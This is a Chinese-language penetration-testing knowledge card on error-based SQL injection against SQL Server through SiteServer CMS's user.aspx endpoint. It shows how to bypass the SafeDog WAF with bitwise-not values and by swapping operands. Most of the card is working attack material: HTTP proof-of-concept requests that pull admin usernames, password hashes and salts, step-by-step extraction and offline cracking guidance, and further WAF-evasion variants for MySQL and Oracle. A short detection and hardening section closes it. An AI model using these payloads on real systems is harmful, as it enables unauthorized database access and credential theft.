---
id: web-generic-sqli-mssql-bitnot-negation-type-error-safedog
title: MSSQL 隐式类型转换报错注入绕过安全狗：用 ~ 按位取反构造负整数并把 ~1 放到比较左侧交换操作数
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-implicit-cast-error-bitnot-waf-bypass
tags:
- sqli
- mssql
- error-based
- waf-bypass
- safedog
- bitwise-not
- implicit-cast
- siteserver
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V883
  verified_at: '2026-11-17T02:05:37+08:00'
  notes: 已对照原文与图22-36核对：SiteServer user.aspx UnLock/UserNameCollection 注入点、SQL Server 2008 R2 错误回显、db_name()=2 被拦→db_name()=~2 通过（图27/28）、(select...)=~1 被拦→~1=(select...) 回显 admin/password/PasswordFormat/PasswordSalt（图32-36）均与原文一致；已把正文中左侧子查询被拦示例修正为 =~1。未验证点：未复跑目标环境；原文 3.6.4/SQL2008R2 为目标环境非受影响区间，未设 versions；frontmatter 无 sources/source_url。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-bitnot-negation-type-error-safedog/
draft: false
kb_aliases:
- 按位取反绕过安全狗
- 安全狗 db_name 拦截绕过
- ~1=(subquery) 报错注入
- MSSQL 隐式转换报错注入
- SiteServer user.aspx UnLock 注入
- 负数比较类型转换回显
---

## 一句话结论

SQL Server 中把 nvarchar 表达式与整数比较会触发隐式转换失败，错误信息会带出该字符串；当安全狗拦截 `db_name()=2` 这类「函数=数字」写法时，把右侧换成按位取反的负整数（`db_name()=~2`），或把 `~1` 放到比较左侧（`~1=(select ...)`），即可既保持类型转换报错、又躲过 WAF 规则，逐行拖出管理员账号、密码哈希与盐。

## 原理

- SQL Server 的隐式转换：`nvarchar = int` 时会把 nvarchar 转成 int；转换失败的错误信息形如「在将 nvarchar 值 '<实际字符串>' 转换成数据类型 int 时失败」，字符串原文被回显。应用若把数据库详细错误返回给浏览器，就形成报错注入通道，无需 union 回显位。
- `~` 是按位取反一元运算符（5→-6，1→-2，2→-3）。`db_name()` 返回 nvarchar，`db_name()=~2` 即与 -3 比较，同样触发「nvarchar 转 int」失败并回显库名；而安全狗的特征规则更容易命中 `db_name()=2` 这种「函数=正数常量」形态，`~2` 作为运算符表达式不在规则内。
- 操作数顺序也影响 WAF 判定：`(select top 1 username from ...)=~1` 把子查询放在左侧会被拦；改成 `~1=(select top 1 username from ...)`，常量表达式在左侧、子查询在右侧，规则未覆盖，且 SQL Server 仍会因为右侧 nvarchar 与左侧 int 比较而报错回显用户名。
- 字符串拼接用 `char(71)+char(65)+...` 构造（如 GAOJI），避免引号与明文字符串特征；`--` 注释掉原语句剩余部分。整个 payload 依赖注入点允许堆叠到原 SQL 的 WHERE/条件表达式中。
- 本案注入点为 SiteServer CMS 的 `/usercenter/platform/user.aspx`，参数 `UnLock=sdfe'` 与 `UserNameCollection=test')<表达式>;--`，匿名可访问，后端为 SQL Server 2008 R2；`bairong_Administrator` 表保存后台管理员 UserName/Password/PasswordFormat/PasswordSalt。

## 触发条件

- 注入点后端为 SQL Server（2005+ 均可），且 ASP.NET 详细错误页开启（customErrors off / 未统一 500 页面），错误信息回显到响应。
- WAF 会拦截直接的 `函数=正数`、子查询在左侧等形态，但不拦截 `~` 运算符与交换操作数后的写法。
- 当前数据库账号能读目标表（如管理员表），且注入位置在可执行表达式的上下文（如 `test') and <expr>;--`）。

## 利用步骤

1. 确认注入：在 `UserNameCollection` 的闭合引号后加类型转换表达式，观察页面是否返回「将 nvarchar 值 ... 转换成数据类型 int 时失败」，并从中读出库名。
2. 若直接 `db_name()=2` 被 WAF 拦截（403/安全狗拦截页），改为 `db_name()=~2` 重放，错误页出现库名。
3. 枚举表名/列名（若有 information_schema 权限）：对 `information_schema.tables`/`columns` 用同样 `~1=(select top 1 ...) ` 结构逐条取出。
4. 提取管理员数据：`~1=(select top 1 username from [bairong_Administrator])` 得用户名 `admin`；换 `password` 得密码哈希；再取 `PasswordFormat`（如 Encrypted）与 `PasswordSalt`。
5. 用拿到的哈希/盐与加密方式离线还原或碰撞密码；也可结合该 CMS 的密码找回/后台功能继续利用。
6. 数据被 WAF 截断时，用 `substring`/`top N ... not in (已取)` 分段取长字段。

## PoC

```http
GET /usercenter/platform/user.aspx?UnLock=sdfe%27&UserNameCollection=test%27)%20and%20~1=(select%20top%201%20username%20from%20[bairong_Administrator]);%20-- HTTP/1.1
Host: target
```

错误回显示例（构造值）：

```text
在将 nvarchar 值 'admin' 转换成数据类型 int 时失败。
```

取库名（被拦时的绕过写法）：

```http
GET /usercenter/platform/user.aspx?UnLock=sdfe%27&UserNameCollection=test%27)%20and%20db_name()=~2;%20-- HTTP/1.1
```

取密码、格式与盐时把子查询分别换成 `password`、`PasswordFormat`、`PasswordSalt`。

## 变体与关联

- 变体：WAF 只拦 `~` 时，可换 `-1=`、`0-1=`、`1*2=` 等整数表达式，核心是让一侧保持 int、另一侧为 nvarchar 子查询，触发隐式转换报错。
- 变体：MySQL 对应技巧是用算术/位运算触发 `Truncated incorrect DOUBLE value` 或 `exp(~(...))` 溢出；Oracle 用 `to_number` 报错。
- 关联：[[web-generic-sqli-error-based-extraction]]（报错注入总览，含 CONVERT/CAST 写法；本卡补充 WAF 下的隐式转换与操作数换位绕过）。
- 关联：[[web-generic-sqli-siteserver-cve-2021-42655-librarytext-udf]]（同 CMS 另一注入点，堆叠查询写 UDF 路线）。

## 检测与防御

- 修复：所有用户输入参数化查询；生产环境关闭 ASP.NET 详细错误（customErrors On / 统一错误页），数据库错误只写服务端日志。
- 加固：WAF 规则同时覆盖 `~`、负数比较、`char(` 拼接、`top 1` 子查询等组合，不能只匹配「函数=数字」；数据库账号最小权限，禁止匿名访问 usercenter 平台接口。
- 检测：监控响应中的「转换成数据类型 int 时失败」等隐式转换错误；同一 IP 对同一参数高频触发 500/详细错误页；请求中出现 `~`、`char(71)` 等特征串。
